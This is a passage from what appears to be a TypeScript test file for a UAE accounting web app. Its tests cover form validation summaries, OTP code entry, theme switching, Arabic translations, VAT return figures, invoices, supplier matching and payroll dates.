	assert.deepEqual(hiddenProblems({ basic: 'required' }, shown, message), [], 'shown: not listed twice');
	assert.deepEqual(hiddenProblems({ iban: 'invalid_iban' }, [], message), [{ id: '', label: 'iban', message: 'Not a valid IBAN' }], 'nothing shown: the summary names it');
	// The server sends its fields in name order: a hidden field refused for the same reason as a shown one comes first.
	const name = [{ id: 'emp-name', label: 'Name', message: 'Required' }];
	assert.deepEqual(
		hiddenProblems({ 'air_ticket.every_months': 'required', name: 'required' }, name, message),
		[{ id: '', label: 'air ticket › every months', message: 'Required' }],
		'the hidden one is listed, the shown one not twice'
	);
	// Abbreviated ids still name their field; two refused lines, one shown.
	const desc = [{ id: 'l1-desc', label: 'Description', message: 'Required' }];
	assert.deepEqual(hiddenProblems({ 'lines.0.account': 'required', 'lines.1.description': 'required' }, desc, message), [{ id: '', label: 'lines › 1 › account', message: 'Required' }]);
	// A shown field the server did not refuse (checked in the browser) accounts for nothing.
	assert.deepEqual(hiddenProblems({ iban: 'invalid_iban' }, [{ id: 'emp-iban', label: 'IBAN', message: 'Required' }], message), [{ id: '', label: 'iban', message: 'Not a valid IBAN' }]);
	// An id that names no word of its field (`emp-pid` shows `person_id`) says it with `data-field`.
	const pid = [{ id: 'emp-pid', label: 'Person code', message: 'Required', field: 'person_id' }];
	assert.deepEqual(hiddenProblems({ designation: 'required', person_id: 'required' }, pid, message), [{ id: '', label: 'designation', message: 'Required' }]);
	const od = [{ id: 'ba-od', label: 'Opening date', message: 'Required', field: 'opening_date' }];
	assert.deepEqual(hiddenProblems({ bank: 'required', opening_date: 'required' }, od, message), [{ id: '', label: 'bank', message: 'Required' }]);
	// Named but not refused: as if unnamed, by its id.
	const stale = [{ id: 'emp-iban', label: 'IBAN', message: 'Required', field: 'iban_old' }];
	assert.deepEqual(hiddenProblems({ name: 'required', iban: 'required' }, stale, message), [{ id: '', label: 'name', message: 'Required' }]);
	// A form's prefix is no word of the field: `ba-name` shows `name`, not `bank` or `opening_balance`.
	const ba = [{ id: 'ba-name', label: 'Name', message: 'Required' }];
	assert.deepEqual(
		hiddenProblems({ bank: 'required', name: 'required', opening_balance: 'required' }, ba, message).map((p) => p.label),
		['bank', 'opening balance']
	);
	type Fake = { id: string; textContent: string | null; getAttribute(n: string): string | null };
	const dom: Record<string, Fake> = { '[id="emp-eid-err"]': { id: '', textContent: 'Required', getAttribute: () => null } };
	const eid: Fake = { id: 'emp-eid', textContent: '', getAttribute: (n) => ({ 'aria-label': 'Emirates ID', 'data-field': 'emirates_id' })[n] ?? null };
	const root = { querySelectorAll: () => [eid], querySelector: (s: string) => dom[s] ?? null };
	assert.deepEqual(problemsIn(root), [{ id: 'emp-eid', label: 'Emirates ID', message: 'Required', field: 'emirates_id' }], 'read from the control');
});

// A control that shows one of two refused fields by mode (`error={errors.a ?? errors.b}`) must name the one it shows:
// a fixed `field` names the other in the other mode, and the refusal summary then matches by likeness.
test('refusal: a control reading two refused fields names the one it shows', () => {
	const value = (tag: string, name: string) => {
		const at = tag.search(new RegExp(`\\s${name}=`));
		if (at < 0) return null;
		const i = tag.indexOf('=', at) + 1;
		if (tag[i] === '"') return tag.slice(i + 1, tag.indexOf('"', i + 1));
		for (let j = i, depth = 0; j < tag.length; j++) {
			if (tag[j] === '{') depth++;
			else if (tag[j] === '}' && --depth === 0) return tag.slice(i + 1, j);
		}
		return null;
	};
	const src = new URL('../../src/', import.meta.url);
	const fixed: string[] = [];
	for (const file of (readdirSync(src, { recursive: true }) as string[]).filter((f) => f.endsWith('.svelte')).sort()) {
		for (const [tag] of readFileSync(new URL(file, src), 'utf8').matchAll(/<(?:Field|Picker|CountrySelect|DimsPicker)\b[\s\S]*?\/>/g)) {
			const [error, field] = [value(tag, 'error'), value(tag, 'field')];
			if (!error || !field || !/\?\?|\|\|/.test(error)) continue;
			const keys = [...error.matchAll(/\w+(?:\.(\w+)|\[(['"`])(.*?)\2\])/g)].map((k) => k[1] ?? k[3]);
			if (keys.includes(field.replace(/^[`'"]|[`'"]$/g, ''))) fixed.push(`${file}: ${field}`);
		}
	}
	assert.deepEqual(fixed, []);
});

import { holidayName } from './holidays.ts';

test('holidays: every one the server names has a name in each language', () => {
	const server = (path: string) => readFileSync(new URL(`../../../backend/${path}`, import.meta.url), 'utf8');
	const names = new Set([
		...[...server('src/attendance.rs').matchAll(/\("(?:holiday|ramadan)", "([^"]+)"|fixed\("([^"]+)"/g)].map((m) => (m[1] ?? m[2])!),
		...[...server('migrations/0115_vat_return_core.sql').matchAll(/^ {4}\('\d{4}-\d\d-\d\d', '((?:[^']|'')+)'/gm)].map((m) => m[1]!.replaceAll("''", "'"))
	]);
	assert.ok(names.size >= 8, [...names].join());
	i18n.locale = 'ar';
	try {
		for (const name of names) assert.match(holidayName(name), /[\u0600-\u06ff]/, name);
		assert.equal(holidayName('Company picnic'), 'Company picnic');
	} finally {
		i18n.locale = 'en';
	}
});

// The compiler drops a space at the edge of a condition or a loop: `{name}{#if late} <b>late</b>{/if}` reads "Saralate".
test('screens: no space that keeps two words apart stands at the edge of a condition', () => {
	type Node = { type: string; data?: string; nodes?: Node[]; [key: string]: unknown };
	const src = new URL('../../src/', import.meta.url);
	const lost: string[] = [];
	for (const file of (readdirSync(src, { recursive: true }) as string[]).filter((f) => f.endsWith('.svelte')).sort()) {
		const text = readFileSync(new URL(file, src), 'utf8');
		// `before`, `after`: content stands right beside the fragment outside its block.
		const walk = (nodes: Node[], before: boolean, after: boolean) => {
			if (before && /^ +(?!\s)/.test(nodes[0]?.data ?? '')) lost.push(`${file}: ${text.slice(nodes[0]!.start as number).slice(0, 60)}`);
			if (after && /\S +$|^ $/.test(nodes.at(-1)?.data ?? '')) lost.push(`${file}: ${text.slice(0, nodes.at(-1)!.end as number).slice(-60)}`);
			nodes.forEach((n, i) => {
				const beside = (x: Node | undefined, edge: RegExp, outside: boolean) => (x ? !(x.type === 'Text' && edge.test(x.data!)) : outside);
				const [prev, next] = [beside(nodes[i - 1], /\s$/, before), beside(nodes[i + 1], /^\s/, after)];
				for (const [key, child] of Object.entries(n)) {
					const inner = (child as Node | null)?.nodes;
					if (inner) walk(inner, n.type.endsWith('Block') && key !== 'fallback' && prev, n.type.endsWith('Block') && key !== 'fallback' && next);
				}
			});
		};
		walk((parse(text, { modern: true }) as unknown as { fragment: Node }).fragment.nodes!, false, false);
	}
	assert.deepEqual(lost, []);
});

import { followDevice, resolveTheme, themeChoice, type Theme } from './theme.ts';

test('theme: the device decides until this browser chooses light or dark, and a switch of the device follows live', () => {
	assert.deepEqual([resolveTheme('auto', true), resolveTheme('auto', false)], ['dark', 'light']);
	assert.deepEqual([resolveTheme('light', true), resolveTheme('dark', false)], ['light', 'dark'], 'a choice ignores the device');
	// Nothing stored follows the device; the old key was written on every visit, so only its "light" was a choice.
	assert.deepEqual([themeChoice(null, null), themeChoice(null, 'dark'), themeChoice(null, 'light')], ['auto', 'auto', 'light']);
	assert.deepEqual([themeChoice('auto', 'light'), themeChoice('dark', 'light'), themeChoice('bogus', null)], ['auto', 'dark', 'auto']);

	const media = Object.assign(new EventTarget(), { matches: true }) as unknown as MediaQueryList & { matches: boolean };
	let choice: 'auto' | Theme = 'auto';
	const painted: Theme[] = [];
	const stop = followDevice(media, () => choice, (t) => painted.push(t));
	const flip = (dark: boolean) => {
		(media as { matches: boolean }).matches = dark;
		media.dispatchEvent(new Event('change'));
	};
	flip(false);
	assert.deepEqual(painted, ['dark', 'light'], 'painted at once, then when the device turned light');
	choice = 'dark';
	flip(false);
	assert.equal(painted.at(-1), 'dark', 'a chosen theme stays when the device switches');
	stop();
	flip(true);
	assert.equal(painted.length, 3, 'no longer followed once stopped');
});

import { codeDigits, complete, enter, press, CODE_LENGTH } from './otp.ts';

test('code boxes: typing moves on, Backspace moves back, a pasted code fills all six, the sixth digit completes it', () => {
	const empty = Array<string>(CODE_LENGTH).fill('');
	// Typing: each digit fills its box and moves to the next; a letter changes nothing.
	let s = enter(empty, 0, '4');
	assert.deepEqual([s.boxes.join(''), s.focus], ['4', 1]);
	assert.deepEqual(enter(s.boxes, 1, 'x'), { boxes: s.boxes, focus: 1 });
	for (const [i, d] of [...'12345'].entries()) s = enter(s.boxes, i + 1, d);
	assert.deepEqual([s.boxes.join(''), s.focus], ['412345', 5], 'the last box keeps the focus');
	assert.ok(complete(s.boxes), 'the sixth digit completes the code (the form submits)');
	assert.ok(!complete(enter(empty, 0, '41234').boxes), 'five digits do not');
	// Backspace: clears the box, or the one before when it is empty, and stays on the cleared box.
	let b = press(s.boxes, 5, 'Backspace')!;
	assert.deepEqual([b.boxes.join(''), b.focus], ['41234', 5]);
	b = press(b.boxes, 5, 'Backspace')!;
	assert.deepEqual([b.boxes.join(''), b.focus], ['4123', 4]);
	assert.deepEqual(press(empty, 0, 'Backspace'), { boxes: empty, focus: 0 }, 'nothing before the first box');
	// A cleared middle box stays empty (no shifting), so the code is incomplete until it is filled again.
	const hole = press(s.boxes, 2, 'Delete')!;
	assert.deepEqual([hole.boxes, hole.focus], [['4', '1', '', '3', '4', '5'], 2]);
	assert.ok(!complete(hole.boxes));
	assert.ok(complete(enter(hole.boxes, 2, '9').boxes));
	// Paste or the device's one-time code: a whole code fills all six whichever box it lands in; a part fills from there.
	assert.deepEqual(enter(empty, 3, '123 456'), { boxes: [...'123456'], focus: 5 });
	assert.deepEqual(enter(empty, 4, '1234567'), { boxes: [...'123456'], focus: 5 }, 'extra digits are dropped');
	assert.deepEqual(enter(empty, 2, '78'), { boxes: ['', '', '7', '8', '', ''], focus: 4 });
	assert.deepEqual(enter(empty, 5, '78').boxes, ['', '', '', '', '', '7'], 'a part never spills past the last box');
	// Arrows, Home and End move; other keys are left to the browser.
	assert.deepEqual([press(empty, 0, 'ArrowLeft')!.focus, press(empty, 2, 'ArrowLeft')!.focus, press(empty, 5, 'ArrowRight')!.focus, press(empty, 3, 'Home')!.focus, press(empty, 1, 'End')!.focus], [0, 1, 5, 0, 5]);
	assert.equal(press(empty, 0, '7'), null);
});

test('code boxes in Arabic: the digits read left to right and an Arabic keypad types the same code', () => {
	// The group is dir="ltr" in either direction, so ArrowLeft is always the box before (no mirroring by language).
	assert.equal(press(Array<string>(CODE_LENGTH).fill(''), 3, 'ArrowLeft')!.focus, 2);
	assert.deepEqual(codeDigits('١٢٣ ٤٥٦'), [...'123456'], 'Arabic-Indic digits become the code the server checks');
	assert.deepEqual(enter(Array<string>(CODE_LENGTH).fill(''), 0, '٧').boxes[0], '7');
});

test('a loan’s true-up: the same rule whatever a share’s return records, its status shown beside it, where each share is added back, and the settlement period’s own return once approved or filed', () => {
	const share = (status: 'open' | 'approved' | 'submitted' | 'filed', group?: boolean) => ({ start: '2025-01-01', amount: '100.00', status, group });
	assert.deepEqual(trueUpNotes([]), []);
	assert.deepEqual(trueUpNotes([{ status: 'open', periods: [share('approved')] }]), ['ctx.trued_earlier', 'ctx.trued_own', 'ctx.trued_interest']);
	assert.deepEqual(trueUpNotes([{ status: 'approved', periods: [share('submitted')] }]), ['ctx.trued_earlier', 'ctx.trued_own', 'ctx.trued_approved', 'ctx.trued_interest']);
	assert.deepEqual(trueUpNotes([{ status: 'submitted', periods: [share('filed')] }]), ['ctx.trued_earlier', 'ctx.trued_own', 'ctx.trued_approved', 'ctx.trued_interest']);
	assert.deepEqual(trueUpNotes([{ status: 'filed', periods: [share('open'), share('filed', true)] }]), ['ctx.trued_earlier', 'ctx.trued_own', 'ctx.trued_group', 'ctx.trued_closed', 'ctx.trued_interest']);
	// Settled in a Tax Group period: the company's own earlier periods have no return of this period to go in; a
	// former member's settlement period is its own again.
	assert.deepEqual(trueUpNotes([{ status: 'open', group: true, periods: [share('filed'), share('filed', true)] }]), ['ctx.trued_earlier', 'ctx.trued_own_in_group', 'ctx.trued_group', 'ctx.trued_interest']);
	assert.deepEqual(trueUpNotes([{ status: 'open', group: true, periods: [share('filed', true)] }]), ['ctx.trued_earlier', 'ctx.trued_group', 'ctx.trued_interest']);
	assert.deepEqual(trueUpNotes([{ status: 'open', periods: [share('filed', true)] }]), ['ctx.trued_earlier', 'ctx.trued_group', 'ctx.trued_interest']);
	assert.deepEqual(['open', 'approved', 'submitted', 'filed'].map((s) => trueUpShare(share(s as 'open'))), ['ctx.trued_unmarked', 'ctx.trued_unmarked', 'ctx.trued_unmarked', 'ctx.trued_marked']);
	assert.deepEqual([trueUpShare(share('filed', true)), trueUpShare(share('open', true))], ['ctx.trued_group_marked', 'ctx.trued_group_unmarked']);
});

import { purchaseTotals } from './purchasing.ts';
import { leaveGuard, trackEdits } from './dismiss.ts';
import { ar as arabic } from './i18n/dicts.ts';

test('purchases add up as the books do: a release from customs suspension brings its VAT, not the goods again', () => {
	const row = (net_aed: string, recoverable_vat_aed: string, more: object = {}) => ({ category: 'cost_of_sales', totals: { net_aed, recoverable_vat_aed }, ...more }) as unknown as Parameters<typeof purchaseTotals>[0][number];
	const list = [
		row('100000.00', '0.00'), // imported into a designated zone, suspended
		row('100000.00', '5000.00', { customs_release: true }),
		row('700.00', '35.00', { approval: 'pending' }),
		row('800.00', '40.00', { reversal: { at: '2026-12-01T00:00:00Z' } }),
		row('20000.00', '0.00', { category: 'supplier_advance' })
	];
	assert.deepEqual(purchaseTotals(list), { count: 2, net: '100000.00', recoverable: '5000.00' });
});

test('invoice list: totals stay per currency, self-billed credit notes count down, the address takes every filter', () => {
	const doc = (currency: string, total: string, due: string, more: object = {}) => ({ kind: 'invoice' as const, currency, total, due, ...more });
	assert.deepEqual(sales.listTotals([doc('USD', '50.10', '50.10'), doc('AED', '1050.00', '50.00'), doc('AED', '0.20', '0.10')]), [
		{ currency: 'AED', total: '1050.20', due: '50.10' },
		{ currency: 'USD', total: '50.10', due: '50.10' }
	]);
	const self = { kind: 'self_billed' as const };
	assert.deepEqual(sales.listTotals([doc('AED', '210.00', '210.00', self), doc('AED', '52.50', '0.00', { ...self, credit_note: true })]), [{ currency: 'AED', total: '157.50', due: '210.00' }]);
	assert.deepEqual(sales.listTotals([]), []);
	for (const f of ['draft', 'overdue', 'unpaid', 'einvoice_late'] as const) assert.ok(sales.INVOICE_FILTERS.includes(f), f);
});

test('leaving with unsaved work asks once, stays on No, and never holds back the sign-in page or a clean form', async () => {
	let [dirty, answer, asked, cancelled] = [true, false, 0, 0];
	const left: string[] = [];
	const nav = (path: string, type = 'link') => ({ type, to: type === 'leave' ? null : { url: new URL(path, 'https://app.test') }, cancel: () => void cancelled++ });
	const guard = leaveGuard(() => dirty, async () => (asked++, answer), (n: ReturnType<typeof nav>) => left.push(n.to!.url.pathname));
	await guard(nav('/c/1/customers'));
	assert.deepEqual([cancelled, asked, left], [1, 1, []], 'No: still here');
	answer = true;
	await guard(nav('/c/1/customers'));
	assert.deepEqual([cancelled, asked, left], [2, 2, ['/c/1/customers']]);
	await guard(nav('/c/1/customers'));
	assert.deepEqual([cancelled, asked], [2, 2], 'the navigation agreed to passes');
	await guard(nav('/c/1/items'));
	assert.deepEqual([cancelled, asked], [3, 3], 'the next one asks again');
	await guard(nav('/c/1/items'));
	await guard(nav('', 'leave'));
	assert.deepEqual([cancelled, asked], [4, 3], 'closing the tab: the browser asks');
	await guard(nav('/login'));
	dirty = false;
	await guard(nav('/c/1/items'));
	assert.deepEqual([cancelled, asked], [4, 3]);
});

test('a form is edited by typing, choosing or a button that changes it, not by searching or by what loads', () => {
	const form = { lines: ['100', '900'], location: '' };
	const edits = trackEdits(() => form);
	const click = (does: () => void) => (edits.on.onclickcapture(), does(), edits.on.onclick());
	const input = (type: string) => edits.on.oninput({ target: { type } } as unknown as Event);
	click(() => {});
	input('search');
	form.location = 'main'; // filled in once the locations load
	click(() => {});
	assert.equal(edits.edited, false);
	click(() => form.lines.splice(1, 1));
	assert.equal(edits.edited, true);
	click(() => {});
	assert.equal(edits.edited, true, 'until it is saved');
	edits.edited = false;
	input('text');
	assert.equal(edits.edited, true);
});

test('Arabic: the FTA is the tax authority, and accounting labels keep their meaning', () => {
	const [e, a]: Record<string, string>[] = [en, arabic];
	assert.deepEqual(Object.keys(e).filter((k) => /\bFTA\b/.test(e[k]!) && a[k]!.includes('التجارة الحرة')), [], 'no free trade area');
	assert.deepEqual([a['st.col.debit'], a['st.col.credit']], [a['lg.debit'], a['lg.credit']]);
	assert.notEqual(a['tr.rec_sign'], a['nav.logout'], 'signing off a reconciliation is not signing out');
	assert.ok(!a['tr.reason.financial_services']!.includes('معفاة'), 'zero-rated is not exempt (Decree-Law Arts. 45, 46)');
	assert.notEqual(a['cl.checks'], 'الشيكات', 'checks, not cheques');
});

import type { OnlineRefund } from './types.ts';

test('A refund the provider sent back is offered for reversal once', () => {
	const refund = (id: string, more = {}) => ({ id, status: 'refunded', amount: '10.00', ...more }) as OnlineRefund;
	const sent = refund('a', { returned_at: '2026-12-01T10:00:00Z' });
	assert.deepEqual(sales.returnedRefunds([sent, refund('b')]), [sent]);
	assert.deepEqual(sales.returnedRefunds([sent, refund('c', { amount: '-10.00', reverses: 'a' })]), []);
});

test('A change of pay is offered from the month being prepared, or on the day it was to come', () => {
	const saved = { basic: '10000', housing: '0', transport: '0', other_allowances: '0', next_pay_from: '2026-12-01' } as Employee;
	const pay = (basic: string) => ({ basic, housing: '0.00', transport: '', other_allowances: '0' });
	assert.equal(payFirstDay(undefined, pay('16000')), '', 'a new employee: from the joining date');
	assert.equal(payFirstDay({ ...saved, basic: '0' }, pay('9000')), '', 'the first pay of someone People added');
	assert.equal(payFirstDay(saved, pay('10000.00')), '');
	assert.equal(payFirstDay(saved, pay('16000')), '2026-12-01');
	const coming = { ...saved, basic: '16000', pay_from: '2026-12-16', coming_pay: { from: '2026-12-16', fixed_monthly: '16000' } };
	assert.deepEqual([payFirstDay(coming, pay('16000')), payFirstDay(coming, pay('15000'))], ['2026-12-16', '2026-12-16']);
	assert.equal(payFirstDay({ ...coming, coming_pay: null }, pay('18000')), '2026-12-01');
});

import { previousBody, previousDays, previousForm, previousRows } from './previousapp.ts';
test('A return asks for the previous app\'s figures of each company that moved in its period', () => {
	assert.deepEqual(previousRows(false), ['1a', '1b', '1c', '1d', '1e', '1f', '1g', '3', '4', '5', '6', '9', '10']);
	assert.deepEqual(previousRows(true).slice(0, 4), ['1a', '1a_online', '1b', '1b_online']);
	assert.equal(previousRows(true).includes('10_online'), false);
	const days = ['typed', 'none', 'new'].map((company) => ({ company, from: '2026-07-01', to: '2026-08-31' }));
	const form = previousForm({
		previous_app_days: days,
		previous_app: {
			typed: { from: '2026-07-01', to: '2026-08-31', boxes: { '1b': { amount: '100000.00', vat: '5000.00' } } },
			none: { from: '2026-07-01', to: '2026-08-31', boxes: {} }
		}
	});
	assert.deepEqual([form.typed!.none, form.none!.none, form.new!.none], [false, true, false]);
	assert.deepEqual(previousDays(form), days, 'sent with the figures');
	// Neither typed nor confirmed: left out, so the return keeps asking.
	const dec = (v: string) => decimalInput(v.trim() || '0');
	assert.deepEqual(previousBody(form, dec), { typed: { '1b': { amount: '100000.00', vat: '5000.00' } }, none: {} });
	form.new!.boxes['9']!.vat = '1,200.50';
	assert.deepEqual(previousBody(form, dec).new, { '9': { amount: '0', vat: '1200.50' } });
	form.typed!.none = true;
	assert.deepEqual(previousBody(form, dec).typed, {}, 'confirmed as none after all');
	// Entered for a cut-over of 15 August: another day asks again, also after "none".
	const july = { from: '2026-07-01', to: '2026-08-15' };
	const moved = previousForm({
		previous_app_days: days,
		previous_app: { typed: { ...july, boxes: { '1b': { amount: '1000.00', vat: '50.00' } } }, none: { ...july, boxes: {} } }
	});
	assert.deepEqual([moved.typed!.boxes['1b'], moved.none!.none, previousBody(moved, dec)], [{ amount: '', vat: '' }, false, {}]);
});

test('A row with something in it is asked for what it lacks, never left out', () => {
	const rows = [{ origin_end: '', amount: '50000' }, { origin_end: '', amount: ' ' }, { origin_end: '2025-12-31', amount: '10' }];
	const kept = typedRows(rows, 'origin_end', 'amount');
	assert.deepEqual(kept, [rows[0], rows[2]], 'only the row left as it was added goes');
	assert.deepEqual(lacking('opening_losses', kept, 'origin_end', 'amount'), { 'opening_losses.0.origin_end': 'required' });
	const blank = { kind: 'other' as const, amount: '', note: '' };
	const typed = [{ ...blank, note: 'Laptop' }, { ...blank, kind: 'damage' as const }, { ...blank, amount: '5' }];
	assert.deepEqual(typedDeductions([blank, ...typed]), typed);
	assert.deepEqual(parseSchedule(';1000;20\n;;\n2026-01-31;1000;20').map((r) => r.date), ['', '2026-01-31'], 'an instalment without its date is refused by the server');
	assert.equal(Number(sumAmounts(['17.6', '46.7', '35.7'])) > 100, false, 'floating point makes it 100.00000000000001');
	assert.equal(Number(sumAmounts(['17.6', '46.7', '35.71'])) > 100, true);
	assert.equal(Number(sumAmounts(['100.10', '200.20', '-300.30'])), 0, 'a transfer its credits use up');
});

test('The direction chosen decides the sign of an entry', () => {
	assert.deepEqual([entryAmount('100', false), entryAmount('100', true), entryAmount('1,500.50', true)], [{ amount: '100' }, { amount: '-100' }, { amount: '-1500.50' }]);
	for (const out of [true, false]) assert.deepEqual(entryAmount('-100', out), { error: 'no_sign' });
	assert.deepEqual([entryAmount(' ', true), entryAmount('0', true), entryAmount('1.005', false), entryAmount('x', false)], [{ error: 'required' }, { error: 'out_of_range' }, { error: 'invalid_decimal' }, { error: 'invalid_decimal' }]);
});

test('Another supplier on an order leaves nothing of the one before', () => {
	const known = [{ name: 'Alpha', trn: '100', email: 'a@alpha.ae', country: 'CN', address: 'Pier 1' }, { name: 'Beta', country: 'AE' }];
	const alpha = namedSupplier(known, '', { name: ' alpha', country: 'AE' });
	assert.deepEqual([alpha.name, alpha.email, alpha.country], ['Alpha', 'a@alpha.ae', 'CN']);
	assert.deepEqual(namedSupplier(known, 'Alpha', { ...alpha, name: 'Beta' }), { name: 'Beta', country: 'AE', trn: '', email: '', address: '' });
	assert.deepEqual(namedSupplier(known, 'Alpha', { ...alpha, name: 'Gamma' }), { name: 'Gamma', country: 'AE', trn: '', email: '', address: '' });
	const typed = { name: 'Gama', email: 'g@gamma.ae', country: 'AE' };
	assert.equal(namedSupplier(known, 'Gamma', typed), typed, 'a new supplier spelt again keeps what was typed for it');
	assert.equal(namedSupplier(known, 'Beta', { name: 'beta', email: 'b@beta.ae', country: 'AE' }).email, 'b@beta.ae', 'the same one keeps an address typed for it');
	const two = [{ name: 'Al Noor', trn: '100123456700003', country: 'AE' }, { name: 'Al Noor', trn: '100123456800003', country: 'AE' }];
	assert.equal(namedSupplier(two, '', { name: 'Al Noor', country: 'AE' }).trn, undefined, 'of two suppliers of one name none is chosen unasked');
	const profiles = two.map((s, i) => ({ ...s, id: String(i), email: null, iban: null, bic: null }));
	assert.deepEqual(orderProfiles(profiles, { name: 'AL NOOR' }).map((p) => p.id), ['0', '1']);
	assert.deepEqual(orderProfiles(profiles, { name: 'Al Noor', trn: '100123456800003' }).map((p) => p.id), ['1']);
	assert.deepEqual(orderProfiles(profiles, { name: 'Al Noor', trn: '100123456900003' }), [], 'a TRN of neither');
});

test('Only hourly work bills its hours', () => {
	const entry = { id: 'e', billable: true, invoice_id: null, running_since: null } as TimeEntry;
	const entries = [entry, { ...entry, id: 'billed', invoice_id: 'i' }, { ...entry, id: 'running', running_since: '2026-12-28T08:00:00Z' }, { ...entry, id: 'own', billable: false }];
	const open = (billing: Parameters<typeof unbilledTime>[0]['billing']) => unbilledTime({ billing, entries }).map((e) => e.id);
	assert.deepEqual([open('project_rate'), open('member_rate'), open('fixed_fee'), open('non_billable')], [['e'], ['e'], [], []]);
});

test('A line of a purchase order shows what its total counts', () => {
	assert.equal(fmtCents(lineNet({ quantity: '1', unit_price: '1.005' })), '1.01', 'half a fils up, as the server');
});

import { convertChoices, keptForm, keptInput, needsReason, stillOffered, unreadable, type InboundDetail, type Kept } from './inbound.ts';

test('A purchase preview is asked for with all that the form says', () => {
	const typed = { category: '', treatment: '', exchange_rate: '3.67', customs: 'reverse_charge', import_value: '', currency: '' };
	const doc = { status: 'ready', parsed: { currency: 'USD', exchange_rate: '3.67' } } as InboundDetail;
	assert.deepEqual(convertChoices(typed, doc), {}, 'the document’s own rate');
	assert.deepEqual(convertChoices({ ...typed, exchange_rate: '3.68' }, doc), { exchange_rate: '3.68' });
	assert.deepEqual(convertChoices({ ...typed, exchange_rate: '3.' }, doc), {}, 'still being typed');
	assert.deepEqual([unreadable(typed), unreadable({ ...typed, exchange_rate: '3.6x' }), unreadable({ ...typed, exchange_rate: '' })], [false, true, false]);
	assert.deepEqual([needsReason(doc), needsReason({ ...doc, totals_match: false }), needsReason({ ...doc, blocking: ['payable'] })], [false, true, true]);
	const goods = { ...typed, treatment: 'import_goods', import_value: '12,000' };
	assert.deepEqual(convertChoices(goods, doc), { treatment: 'import_goods', import_value: '12000' });
	assert.deepEqual(convertChoices({ ...goods, customs: 'suspended' }, doc), { treatment: 'import_goods', customs: 'suspended' });
	assert.deepEqual(convertChoices({ ...goods, treatment: 'zero' }, doc), { treatment: 'zero' });
	// A currency is said only where the document leaves it open; a sale raised by the customer takes no purchase options.
	const open = { ...doc, currency_unsure: true, parsed: { currency: 'AED' } } as InboundDetail;
	assert.deepEqual(convertChoices({ ...typed, currency: 'USD', exchange_rate: '3.6725' }, open), { currency: 'USD', exchange_rate: '3.6725' });
	assert.deepEqual(convertChoices({ ...typed, currency: 'USD' }, doc), {});
	assert.deepEqual(convertChoices({ ...typed, category: 'rent' }, { ...doc, raised_by_buyer: true }), {});
});

test('A chosen advance or order stays only while the document, read in its currency, offers it', () => {
	const usd = { advances: [{ id: 'usd' }], order_choices: [{ id: 'po' }] } as Pick<InboundDetail, 'advances' | 'order_choices'>;
	assert.deepEqual(stillOffered({ advance_id: 'usd', order: 'po' }, usd), { advance_id: 'usd', order: 'po' });
	assert.deepEqual(stillOffered({ advance_id: 'aed', order: 'po' }, { advances: [] }), { advance_id: '', order: '' });
});

test('A statement that only gives earlier lines the bank’s ids is imported', () => {
	assert.deepEqual([{ new: 0, corrections: 0, identified: 1 }, { new: 0, corrections: 0, identified: 0 }].map(brings), [true, false]);
});

test('Each part of a split rule that is income asks for its VAT treatment', () => {
	// A loan's repayment: 100 of interest, exempt, and the principal.
	const parts = [{ account: '4150', vat: '' }, { account: '1500', vat: '' }];
	assert.deepEqual(unchosenVat(parts), { 'splits.0.vat': 'required' });
	assert.deepEqual(unchosenVat([{ ...parts[0]!, vat: 'exempt' }, parts[1]!]), {});
});

test('What an expected bill passes on comes back from the form as it was', () => {
	const line = { category: 'software', account: null, project_id: null, dims: { branch: 'dxb' }, deductibility: null, attribution: 'residual', recoverable_percent: '60', employee_benefit: null };
	const kept: Kept = { service_start: '2027-01-01', service_end: '2027-12-31', project_id: null, dims: {}, private_percent: '0', connected_person: false, intended_payment_method: null, custom_fields: {}, lines: [line] };
	assert.equal(keptForm(kept).lines[0]!.account, '');
	assert.deepEqual(keptInput(keptForm(kept)), kept);
});

test('an e-invoice dated today keeps its date of supply, but for a continuous supply', () => {
	const inv = (transaction_flags: string, supply_date?: string) => ({ issue_date: '2027-09-30', supply_date, transaction_flags });
	assert.equal(calendar.redatedSupply(inv('00000000'), '2027-10-01'), '2027-09-30');
	assert.equal(calendar.redatedSupply(inv('00000000', '2027-09-20'), '2027-10-01'), '2027-09-20');
	assert.equal(calendar.redatedSupply(inv('00001000'), '2027-10-01'), undefined);
	assert.equal(calendar.redatedSupply(inv('00011000', '2027-09-30'), '2027-10-01'), '2027-10-01');
	assert.equal(calendar.redatedSupply(inv('00000000'), '2027-09-30'), undefined);
	// The rate of 30 September stays with a supply of that day only.
	const rate = (flags: string, more = {}) => calendar.redatedRate({ ...inv(flags), exchange_rate: '4', ...more }, '2027-10-01');
	assert.deepEqual([rate('00000000'), rate('00001000'), rate('00001000', { kind: 'credit_note' })], ['4', undefined, '4']);
	// The copy of an invoice of an earlier VAT return: no day of supply of its own, and the rate of that invoice's.
	const copy = { ...inv('00000000'), supply_dropped: '2027-08-31', exchange_rate: '4' };
	assert.deepEqual([calendar.redatedSupply(copy, '2027-10-01'), calendar.redatedRate(copy, '2027-10-01')], [undefined, '4']);
});

import { wholeInput } from './calc.ts';
test('percentages and days of the settings take Arabic digits, and only whole numbers up to their limit', () => {
	assert.equal(wholeInput('٤٠', 100), '40');
	assert.equal(wholeInput(' 100 ', 100), '100');
	for (const bad of ['101', '40.5', '-1', '', 'x']) assert.equal(wholeInput(bad, 100), null, bad);
});

test('the expiry report and its downloads ask for the days typed, up to ten years', () => {
	assert.equal(expiryQuery('١٠٩٥', ''), 'days=1095');
	assert.equal(expiryQuery('1095', 'l1', 'csv'), 'days=1095&location=l1&format=csv');
	assert.equal(expiryQuery('3650', ''), 'days=3650');
	assert.equal(expiryQuery('0', ''), 'days=0');
	assert.equal(expiryQuery(' ', ''), '', 'the company’s window');
	for (const bad of ['3651', '30.5', 'x']) assert.equal(expiryQuery(bad, 'l1'), null, bad);
});

import { soldBefore } from './marketplaces.ts';
import { NO_LINK_CHECKS } from './types.ts';
test('a report is booked once every refund says whether its order was sold before the VAT registration', () => {
	const refunds = [{ order: 'M2', amount: '2100.00' }, { order: '2026-04-10', date: '2026-04-10', amount: '50.00' }];
	assert.equal(soldBefore(refunds, { M2: 'before' }), undefined, 'one is not answered');
	assert.deepEqual(soldBefore(refunds, { M2: 'before', '2026-04-10': 'after' }), ['M2']);
	assert.deepEqual(soldBefore(refunds, { M2: 'after', '2026-04-10': 'after' }), []);
	assert.equal(soldBefore([], {}), undefined, 'nothing was asked');
});

test('a shortage in a designated zone opens its item, and what is owned at the end of a registration opens nothing', () => {
	assert.deepEqual(checkLinks('designated_zone_shortage', ['i1'], () => 'c1'), ['/c/c1/items?open=i1']);
